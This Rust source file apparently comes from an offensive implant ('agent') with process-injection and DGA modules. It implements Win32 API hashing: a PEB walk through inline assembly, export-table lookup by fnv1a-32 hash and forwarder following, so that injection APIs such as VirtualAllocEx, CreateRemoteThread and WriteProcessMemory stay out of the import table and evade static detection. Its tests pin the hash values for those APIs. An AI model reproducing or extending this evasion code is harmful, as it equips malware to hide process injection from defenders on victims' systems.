// src/agent/injection/windows/resolve.rs
//! Lazy Win32 API resolution. Sensitive APIs are resolved at first call by
//! fnv1a-32 name hash (PEB walk for the module base, export-table walk for
//! the function) so they never appear in the PE import table at rest.
//!
//! The hash fn compiles on every target so its stability vectors run in
//! host-side unit tests; the resolver machinery is Windows-only. This file
//! is declared via #[path] from injection/mod.rs for that reason.

/// fnv1a-32 over raw bytes. The codebase's hash convention is the fnv1a
/// family (agent/dga.rs fnv1a_mix, scripting/helpers.rs fnv1a_hash); this
/// variant is const + u32 so it fits import hashing at compile time.
pub const fn fnv1a_32(bytes: &[u8]) -> u32 {
    let mut h: u32 = 0x811c_9dc5;
    let mut i = 0usize;
    while i < bytes.len() {
        h ^= bytes[i] as u32;
        h = h.wrapping_mul(0x0100_0193);
        i += 1;
    }
    h
}

/// Parse the module half of an export forwarder string ("KERNELBASE.Func",
/// "NTDLL.RtlXxx", "kernelbase.dll.Func") into a lowercase, ".dll"-suffixed,
/// NUL-terminated module name suitable for the PEB walk / LoadLibrary.
///
/// Returns `(buffer, len_without_nul)`; the function half starts right after
/// the '.' in the original string and is handled by the caller. Pure and
/// cross-platform so the parsing rules are unit-testable off Windows.
///
/// This matters because several of the APIs we resolve (e.g.
/// FindFirstStreamW / FindNextStreamW / SetFileTime on Windows 10+ and
/// Server 2016+) are forwarded from kernel32 to kernelbase; treating a
/// forwarder RVA as "unresolvable" (returning 0) used to make the caller
/// transmute and CALL address 0, killing the agent process instantly.
pub fn parse_forwarder_module(s: &[u8]) -> Option<([u8; 80], usize)> {
    let dot = s.iter().position(|&c| c == b'.' || c == 0)?;
    if s[dot] != b'.' || dot == 0 || dot > 64 {
        return None;
    }
    let mut buf = [0u8; 80];
    for i in 0..dot {
        let c = s[i];
        // Module names are ASCII; lowercase for the peb_find hash compare.
        buf[i] = if c.is_ascii_uppercase() { c + 32 } else { c };
    }
    let mut end = dot;
    if !(end >= 4 && &buf[end - 4..end] == b".dll") {
        buf[end..end + 4].copy_from_slice(b".dll");
        end += 4;
    }
    // buf[end] is already 0 (NUL terminator for LoadLibrary).
    Some((buf, end))
}

#[cfg(target_os = "windows")]
mod imp {
    use super::fnv1a_32;
    use std::ffi::c_void;
    use std::sync::OnceLock;

    // ── PEB walk (no imports needed) ─────────────────────────────────────

    #[cfg(target_arch = "x86_64")]
    unsafe fn peb() -> *mut u8 {
        let peb: *mut u8;
        std::arch::asm!("mov {0}, gs:[0x60]", out(reg) peb, options(nostack, preserves_flags));
        peb
    }

    #[cfg(target_arch = "x86")]
    unsafe fn peb() -> *mut u8 {
        let peb: *mut u8;
        std::arch::asm!("mov {0}, fs:[0x30]", out(reg) peb, options(nostack, preserves_flags));
        peb
    }

    // LDR offsets (stable since NT): x64: Ldr@+0x18, InMemoryOrder links
    // head @ldr+0x20, entry = link-0x10, DllBase@entry+0x30, BaseDllName
    // (UNICODE_STRING) @entry+0x58. x86: Ldr@+0x0C, head @ldr+0x14,
    // entry = link-0x08, DllBase@entry+0x18, BaseDllName@entry+0x2C.
    #[cfg(target_arch = "x86_64")]
    const LDR_OFF: usize = 0x18;
    #[cfg(target_arch = "x86_64")]
    const LIST_OFF: usize = 0x20;
    #[cfg(target_arch = "x86_64")]
    const LINK_TO_ENTRY: usize = 0x10;
    #[cfg(target_arch = "x86_64")]
    const DLLBASE_OFF: usize = 0x30;
    #[cfg(target_arch = "x86_64")]
    const BASENAME_OFF: usize = 0x58;
    #[cfg(target_arch = "x86")]
    const LDR_OFF: usize = 0x0C;
    #[cfg(target_arch = "x86")]
    const LIST_OFF: usize = 0x14;
    #[cfg(target_arch = "x86")]
    const LINK_TO_ENTRY: usize = 0x08;
    #[cfg(target_arch = "x86")]
    const DLLBASE_OFF: usize = 0x18;
    #[cfg(target_arch = "x86")]
    const BASENAME_OFF: usize = 0x2C;

    /// fnv1a-32 over a UTF-16 module base name, ASCII-lowercased, so the
    /// compare is case-insensitive against lowercase b"kernel32.dll" style
    /// hashes.
    unsafe fn hash_wide_lowercase(buf: *const u16, chars: usize) -> u32 {
        let mut h: u32 = 0x811c_9dc5;
        for i in 0..chars {
            let mut c = *buf.add(i) as u32;
            if c >= 'A' as u32 && c <= 'Z' as u32 {
                c += 32;
            }
            // Module names are ASCII; high bytes would only break a match.
            h ^= c & 0xff;
            h = h.wrapping_mul(0x0100_0193);
        }
        h
    }

    /// Base address of an already-loaded module whose lowercase base name
    /// hashes to `name_hash`, or 0.
    unsafe fn peb_find(name_hash: u32) -> usize {
        let peb = peb();
        if peb.is_null() {
            return 0;
        }
        let ldr = *(peb.add(LDR_OFF) as *const usize);
        if ldr == 0 {
            return 0;
        }
        let head = ldr + LIST_OFF;
        let mut link = *(head as *const usize);
        while link != 0 && link != head {
            let entry = link - LINK_TO_ENTRY;
            let base = *( (entry + DLLBASE_OFF) as *const usize);
            let name_len = *((entry + BASENAME_OFF) as *const u16) as usize / 2;
            let name_buf = *((entry + BASENAME_OFF + std::mem::size_of::<usize>()) as *const usize)
                as *const u16;
            if !name_buf.is_null() && name_len > 0 {
                if hash_wide_lowercase(name_buf, name_len) == name_hash {
                    return base;
                }
            }
            link = *(link as *const usize);
        }
        0
    }

    // ── Export table walk ────────────────────────────────────────────────

    /// fnv1a-32 over a NUL-terminated export name (exact case).
    unsafe fn hash_cstr(mut p: *const u8) -> u32 {
        let mut h: u32 = 0x811c_9dc5;
        while *p != 0 {
            h ^= *p as u32;
            h = h.wrapping_mul(0x0100_0193);
            p = p.add(1);
        }
        h
    }

    /// Resolve an export by name hash from a loaded module base. Returns 0
    /// on any parse failure. Forwarded exports (e.g. kernel32 ->
    /// KERNELBASE.FindFirstStreamW on Windows 10+/Server 2016+) are
    /// followed to the real implementation; returning 0 for them is what
    /// made `ads:list` jump to address 0 and kill the agent.
    unsafe fn eat_lookup(base: usize, name_hash: u32) -> usize {
        eat_lookup_depth(base, name_hash, 0)
    }

    unsafe fn eat_lookup_depth(base: usize, name_hash: u32, depth: u32) -> usize {
        if base == 0 {
            return 0;
        }
        let b = base as *const u8;
        if *(b as *const u16) != 0x5a4d {
            return 0; // MZ
        }
        let nt_off = *(b.add(0x3c) as *const i32) as usize;
        let nt = b.add(nt_off);
        if *(nt as *const u32) != 0x0000_4550 {
            return 0; // PE\0\0
        }
        // Export directory is data dir 0 in the optional header:
        // PE32+ RVA@nt+24+0x70, PE32 RVA@nt+24+0x60; size follows at +4.
        #[cfg(target_arch = "x86_64")]
        let dir_off = 24 + 0x70;
        #[cfg(target_arch = "x86")]
        let dir_off = 24 + 0x60;
        let export_rva = *(nt.add(dir_off) as *const u32) as usize;
        let export_size = *(nt.add(dir_off + 4) as *const u32) as usize;
        if export_rva == 0 {
            return 0;
        }
        let dir = b.add(export_rva);
        let num_names = *(dir.add(0x18) as *const u32) as usize;
        let funcs_rva = *(dir.add(0x1c) as *const u32) as usize;
        let names_rva = *(dir.add(0x20) as *const u32) as usize;
        let ords_rva = *(dir.add(0x24) as *const u32) as usize;
        let names = b.add(names_rva) as *const u32;
        let ords = b.add(ords_rva) as *const u16;
        let funcs = b.add(funcs_rva) as *const u32;
        for i in 0..num_names {
            let name_rva = *names.add(i) as usize;
            if hash_cstr(b.add(name_rva)) == name_hash {
                let ord = *ords.add(i) as usize;
                let fn_rva = *funcs.add(ord) as usize;
                if fn_rva >= export_rva && fn_rva < export_rva + export_size {
                    // RVA points INTO the export directory: this is a
                    // forwarder string ("MODULE.Function"), not code.
                    return follow_forwarder(b.add(fn_rva), depth);
                }
                return base + fn_rva;
            }
        }
        0
    }

    /// Follow a forwarder string ("MODULE.Function") to the real export.
    /// `depth` bounds reverse-forwarding cycles (misdirected api-set
    /// chains exist in the wild). Returns 0 when the chain cannot be
    /// resolved; the caller MUST treat 0 as "unavailable" and never call it.
    unsafe fn follow_forwarder(fwd: *const u8, depth: u32) -> usize {
        if depth >= 4 {
            return 0;
        }
        // Bound the scan: a forwarder string is short; never read past 160
        // bytes so a malformed table cannot drag us across a page guard.
        let s = std::slice::from_raw_parts(fwd, 160);
        let (buf, len) = match super::parse_forwarder_module(s) {
            Some(v) => v,
            None => return 0,
        };
        // The function half starts right after the '.' in the original
        // (exact-case, NUL-terminated) string.
        let dot = s.iter().position(|&c| c == b'.').unwrap_or(0);
        let fn_hash = hash_cstr(fwd.add(dot + 1));

        let base = {
            let b = peb_find(fnv1a_32(&buf[..len]));
            if b != 0 {
                b
            } else {
                // e.g. an api-set target not in the loader list yet;
                // LoadLibrary resolves api-ms-win-* virtual names too.
                load_library(&buf[..=len])
            }
        };
        if base == 0 {
            return 0;
        }
        eat_lookup_depth(base, fn_hash, depth + 1)
    }

    /// LoadLibraryA resolved from kernel32's export table, used only when
    /// the PEB walk misses (module not yet loaded).
    unsafe fn load_library(name_nul: &[u8]) -> usize {
        type F = unsafe extern "system" fn(*const i8) -> *mut c_void;
        let k32 = peb_find(fnv1a_32(b"kernel32.dll"));
        let p = eat_lookup(k32, fnv1a_32(b"LoadLibraryA"));
        if p == 0 {
            return 0;
        }
        let f: F = std::mem::transmute(p);
        f(name_nul.as_ptr() as *const i8) as usize
    }

    // ── Public surface (used by the generated wrappers) ──────────────────

    /// Module base by name; `module` is lowercase and NUL-terminated
    /// (b"kernel32.dll\0") so the LoadLibrary fallback can pass it through.
    /// Cached per known module; 0 only if the module truly cannot load.
    pub fn mod_handle(module: &'static [u8]) -> usize {
        macro_rules! cached {
            ($cell:ident) => {{
                static $cell: OnceLock<usize> = OnceLock::new();
                *$cell.get_or_init(|| unsafe {
                    let plain = &module[..module.len() - 1]; // strip NUL
                    let h = fnv1a_32(plain);
                    let base = peb_find(h);
                    if base != 0 {
                        base
                    } else {
                        load_library(module)
                    }
                })
            }};
        }
        match module {
            b"kernel32.dll\0" => cached!(K32),
            b"ntdll.dll\0" => cached!(NTDLL),
            b"advapi32.dll\0" => cached!(ADVAPI),
            b"user32.dll\0" => cached!(USER32),
            b"gdi32.dll\0" => cached!(GDI32),
            b"crypt32.dll\0" => cached!(CRYPT32),
            b"psapi.dll\0" => cached!(PSAPI),
            b"wevtapi.dll\0" => cached!(WEVTAPI),
            b"mscoree.dll\0" => cached!(MSCOREE),
            b"shell32.dll\0" => cached!(SHELL32),
            _ => cached!(OTHER),
        }
    }

    /// Resolve an export pointer by name hash from a module base. Caller
    /// caches the result in its own OnceLock; 0 means unresolved.
    pub fn resolve_ptr(module: &'static [u8], name_hash: u32) -> usize {
        let base = mod_handle(module);
        unsafe { eat_lookup(base, name_hash) }
    }
}

#[cfg(target_os = "windows")]
pub use imp::{mod_handle, resolve_ptr};

/// Sentinel convention shared by every lazily-resolved wrapper:
/// resolve_ptr returns 0 when an export (or its forwarder chain) cannot
/// be resolved, and the wrapper must bail with a type-appropriate failure
/// value instead of transmuting+calling address 0 (instant AV; the
/// panic=abort build gives no unwind). Wrappers use the literal
/// `if p == 0` form per the win_ffi.rs style; this predicate pins the
/// convention for host-side unit tests.
pub const fn unresolved(p: usize) -> bool {
    p == 0
}

#[cfg(test)]
mod tests {
    use super::fnv1a_32;

    // Stability vectors: fnv1a-32 reference values (offset 0x811c9dc5,
    // prime 0x01000193), cross-checked against the public definition.
    #[test]
    fn fnv1a_32_vectors() {
        assert_eq!(fnv1a_32(b""), 0x811c_9dc5);
        assert_eq!(fnv1a_32(b"a"), 0xe40c_292c);
        assert_eq!(fnv1a_32(b"VirtualAllocEx"), 0xaeb6_049c);
        assert_eq!(fnv1a_32(b"kernel32.dll"), 0xa3e6_f6c3);
        assert_eq!(fnv1a_32(b"CreateRemoteThread"), 0xc398_c463);
    }

    #[test]
    fn fnv1a_32_is_case_sensitive_for_exports() {
        // EAT names are case-sensitive; module compare lowercases instead.
        assert_ne!(fnv1a_32(b"openprocess"), fnv1a_32(b"OpenProcess"));
    }

    #[test]
    fn fnv1a_32_stable_across_calls() {
        assert_eq!(fnv1a_32(b"WriteProcessMemory"), fnv1a_32(b"WriteProcessMemory"));
    }

    // ── Zero-pointer guard convention (the crash class itself) ────────

    #[test]
    fn unresolved_only_for_zero() {
        assert!(super::unresolved(0));
        assert!(!super::unresolved(1));
        assert!(!super::unresolved(usize::MAX));
    }

    /// Source-level audit: every wrapper that resolves an export through
    /// resolve_ptr and later transmutes the result must check for the 0
    /// sentinel first. A single missed guard is a jump to address 0 and
    /// instant process death (panic=abort, no unwind), so this invariant
    /// is pinned here and cannot regress silently.
    #[test]
    fn every_resolve_ptr_wrapper_guards_zero() {
        let src_root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
        let mut files: Vec<std::path::PathBuf> = Vec::new();
        let mut stack = vec![src_root];
        while let Some(dir) = stack.pop() {
            for ent in std::fs::read_dir(&dir).expect("read src dir") {
                let p = ent.expect("dir entry").path();
                if p.is_dir() {
                    stack.push(p);
                } else if p.extension().map(|e| e == "rs").unwrap_or(false) {
                    files.push(p);
                }
            }
        }
        let mut offenders: Vec<String> = Vec::new();
        for f in &files {
            let text = std::fs::read_to_string(f).expect("read source file");
            let bytes = text.as_bytes();
            for (idx, _) in text.match_indices("resolve_ptr(") {
                // Look ahead from the resolve call: when a transmute
                // follows within the same wrapper body, a zero check must
                // appear in the window. Accepted forms: `p == 0` / `p != 0`
                // guards and null-pointer checks (`is_null()`).
                let mut window_end = (idx + 1500).min(text.len());
                while window_end < text.len() && !text.is_char_boundary(window_end) {
                    window_end += 1;
                }
                let window = &text[idx..window_end];
                if !window.contains("transmute") {
                    continue;
                }
                let guarded = window.contains("== 0")
                    || window.contains("!= 0")
                    || window.contains("is_null()");
                if !guarded {
                    let line = bytes[..idx].iter().filter(|&&b| b == b'\n').count() + 1;
                    offenders.push(format!("{}:{}", f.display(), line));
                }
            }
        }
        assert!(
            offenders.is_empty(),
            "resolve_ptr result transmuted without a zero guard:\n{}",
            offenders.join("\n")
        );
    }

    // ── Forwarder-string parsing (the FindFirstStreamW crash class) ─────

    #[test]
    fn forwarder_module_basic_kernelbase() {
        let (buf, len) = super::parse_forwarder_module(b"KERNELBASE.FindFirstStreamW\0")
            .expect("valid forwarder");
        assert_eq!(&buf[..len], b"kernelbase.dll");
        assert_eq!(buf[len], 0, "NUL-terminated for LoadLibrary");
    }

    #[test]
    fn forwarder_module_ntdll() {
        let (buf, len) = super::parse_forwarder_module(b"NTDLL.RtlAllocateHeap\0").expect("valid");
        assert_eq!(&buf[..len], b"ntdll.dll");
    }

    #[test]
    fn forwarder_module_existing_dll_suffix_not_doubled() {
        let (buf, len) = super::parse_forwarder_module(b"kernelbase.dll.Foo\0").expect("valid");
        assert_eq!(&buf[..len], b"kernelbase.dll");
    }

    #[test]
    fn forwarder_module_apiset_name() {
        let (buf, len) = super::parse_forwarder_module(b"api-ms-win-core-file-l1-1-0.FindFirstFileW\0")
            .expect("valid");
        assert_eq!(&buf[..len], b"api-ms-win-core-file-l1-1-0.dll");
    }

    #[test]
    fn forwarder_module_hash_matches_peb_convention() {
        // The whole point: the parsed module must hash exactly like the
        // lowercase name the PEB walk compares against.
        let (buf, len) = super::parse_forwarder_module(b"KERNELBASE.FindNextStreamW\0").unwrap();
        assert_eq!(super::fnv1a_32(&buf[..len]), super::fnv1a_32(b"kernelbase.dll"));
    }

    #[test]
    fn forwarder_module_rejects_garbage() {
        assert!(super::parse_forwarder_module(b"").is_none());
        assert!(super::parse_forwarder_module(b"no-dot-here\0").is_none());
        assert!(super::parse_forwarder_module(b".Func\0").is_none());
        assert!(super::parse_forwarder_module(&[b'A'; 100]).is_none());
    }

    // Resolver cache behavior requires a real Windows module table; runs
    // only in Windows test builds.
    #[cfg(target_os = "windows")]
    #[test]
    fn resolver_cache_returns_same_pointer_twice() {
        use super::{mod_handle, resolve_ptr};
        let a = mod_handle(b"kernel32.dll\0");
        let b = mod_handle(b"kernel32.dll\0");
        assert_ne!(a, 0);
        assert_eq!(a, b, "module base is cached");
        let p1 = resolve_ptr(b"kernel32.dll\0", fnv1a_32(b"GetLastError"));
        let p2 = resolve_ptr(b"kernel32.dll\0", fnv1a_32(b"GetLastError"));
        assert_ne!(p1, 0);
        assert_eq!(p1, p2, "export resolution is stable");
    }
}
